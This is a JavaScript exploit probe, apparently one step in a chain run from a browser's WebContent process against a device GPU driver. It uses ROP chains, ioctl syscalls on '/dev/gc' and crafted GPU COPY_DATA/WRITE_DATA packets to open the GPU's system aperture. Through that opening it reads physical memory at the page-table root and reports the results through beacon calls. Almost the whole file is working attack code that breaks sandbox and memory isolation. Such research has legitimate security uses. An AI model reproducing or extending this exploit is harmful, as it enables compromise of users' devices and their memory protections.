// probe562 — system-aperture identity oracle (GPU VA == host PA) on the
// vmid0 page-table root.
//
// Model (verified statically + against the upstream AMD gfxhub_v1_0 driver):
//   [0x2985<<18, 0x2986<<18) is the GMC system aperture.  Inside that window
//   the GFXHUB translates GPU VA == PA (the identity path used by vmid0).
//   The aperture is closed at runtime (LOW=1, HIGH=0) and the only proven way
//   to write those registers from WebContent is COPY_DATA mem->reg
//   (probe452/453).  The first run read the live vmid0 PT base (0x64de0005);
//   the PT root is < 4 GiB so the high dword is 0.
//
// Checkpoints, one ROP chain each:
//   R1  read 0x28eb (PT lo)                      -> P562LO
//   R2  open the PT-arena window, then close     -> P562A (activation survived)
//   R3  open, COPY_DATA src_sel=2 read PT+4, close -> P562 (val)
//
// Expected: PT root entry 0 == 0x40000000000000, so the dword at PT+4 is
// 0x00400000 (PT+0 is 0 and not distinctive).  A fault/default result means
// the aperture does not apply to TC/L2 data accesses.
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const MEM_LO = 0x00144000, MEM_HI = 0x000000f8; // GPU VA 0xf800144000 (probe355/452)
globalThis.POC_ROUNDS = 4;

let P = 0, C = 0, ro = 0, fd = -1;
let F = [];
let ptlo = -1, ptpa = 0, win = 0, val = -2, aborted = 0, survived = 0;

function zero(f) { for (let i = 0; i < 72; i++) write8(f + i, 0); }
function wr(f, value) { // WRITE_DATA dst_sel=2 (TC/L2) -> GPU VA MEM
  zero(f);
  write32(f + 0x30, 0x80000000); write32(f + 0x34, 0x80000000);
  write32(f + 0x38, 0xc0001000); write32(f + 0x3c, 0);
  write32(f + 0x04, 0xc0033700); write32(f + 0x08, 0x00000200);
  write32(f + 0x0c, MEM_LO); write32(f + 0x10, MEM_HI); write32(f + 0x14, value);
  write32(f + 0x18, 0xc0001000); write32(f + 0x1c, 0);
}
function cpm(f, lo, hi, dst) { // COPY_DATA src_sel=2 (TC/L2 VA) -> register
  zero(f);
  write32(f + 0x30, 0x80000000); write32(f + 0x34, 0x80000000);
  write32(f + 0x38, 0xc0011000); write32(f + 0x3c, 0);
  write32(f + 0x04, 0x80000000); write32(f + 0x08, 0xc0044000);
  write32(f + 0x0c, 0x00100002); write32(f + 0x10, lo); write32(f + 0x14, hi);
  write32(f + 0x18, dst); write32(f + 0x1c, 0);
}
function cpr(f, src, dst) { // COPY_DATA reg -> reg (probe291/293)
  zero(f);
  write32(f + 0x30, 0x80000000); write32(f + 0x34, 0x80000000);
  write32(f + 0x38, 0xc0011000); write32(f + 0x3c, 0);
  write32(f + 0x04, 0x80000000); write32(f + 0x08, 0xc0044000);
  write32(f + 0x0c, 0x00000000); write32(f + 0x10, src); write32(f + 0x14, 0);
  write32(f + 0x18, dst); write32(f + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  for (let i = 0; i < 10; i++) F.push(malloc(72));
  globalThis.POC_OUTPUT_EACH_ROUND = true;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function val32() { return Number((u64(ro) >> 8n) & 0xffffffffn) >>> 0; }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (f, tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, f], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = () => ({ address: t.errno_fn, args: [], tag: 'errno' });

  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER()];
  if (R === 1) {
    cpr(F[0], 0x28eb, 0x226e);
    return [FR(F[0], 'f_lo'), RD('r_lo0'), CL('c_lo'), RD('r_lo1'), ER()];
  }
  if (R === 2 || R === 3) {
    if (R === 2) {
      if (ptlo < 0) { aborted = 1; return [ER()]; }
      let lo = ptlo >>> 0;
      let pa = (BigInt(lo) & ~0x3fn);
      if (pa <= 0n || pa >= 0x400000000n || (pa & 0xfffn) !== 0n) { aborted = 1; return [ER()]; } // < 16 GiB DRAM
      ptpa = Number(pa);
      win = Math.floor(ptpa / 0x40000) >>> 0; // 256 KiB window containing PT root
    }
    if (aborted) return [ER()];
    const doRead = (R === 3);
    const rdva = ptpa + 4;
    const rdLo = rdva >>> 0, rdHi = Math.floor(rdva / 0x100000000) >>> 0;
    // open: LOW first (current HIGH=0 keeps it closed), then HIGH
    wr(F[1], win); cpm(F[2], MEM_LO, MEM_HI, 0x2985);
    wr(F[3], (win + 1) >>> 0); cpm(F[4], MEM_LO, MEM_HI, 0x2986);
    if (doRead) cpm(F[5], rdLo, rdHi, 0x226e);
    // close: HIGH=0 first, then restore LOW=1 like the driver
    wr(F[6], 0); cpm(F[7], MEM_LO, MEM_HI, 0x2986);
    wr(F[8], 1); cpm(F[9], MEM_LO, MEM_HI, 0x2985);
    const seq = [1, 2, 3, 4];
    if (doRead) seq.push(5);
    seq.push(6, 7, 8, 9);
    const c = [];
    for (const i of seq) { c.push(FR(F[i], 'f' + i)); c.push(RD('r' + i)); c.push(CL('c' + i)); }
    if (doRead) c.push(RD('res'));
    c.push(ER());
    return c;
  }
  if (R === 4) { val = val32(); return [ER()]; }
  return [ER()];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); return false; }
  if (R === 1) { ptlo = val32(); beacon('P562LO', `lo=0x${(ptlo >>> 0).toString(16)}`); return false; }
  if (R === 2) {
    survived = aborted ? 0 : 1;
    beacon('P562A', `ptlo=0x${(ptlo >>> 0).toString(16)}|ptpa=0x${ptpa.toString(16)}` +
      `|win=0x${(win * 0x40000).toString(16)}|survived=${survived}|abort=${aborted}`);
    return false;
  }
  if (R === 3) {
    val = val32();
    beacon('P562', `ptpa=0x${ptpa.toString(16)}|val=0x${(val >>> 0).toString(16)}` +
      `|ident=${val === 0x00400000 ? 1 : 0}|abort=${aborted}`);
    return false;
  }
  return false;
}
function poc_finish() {}
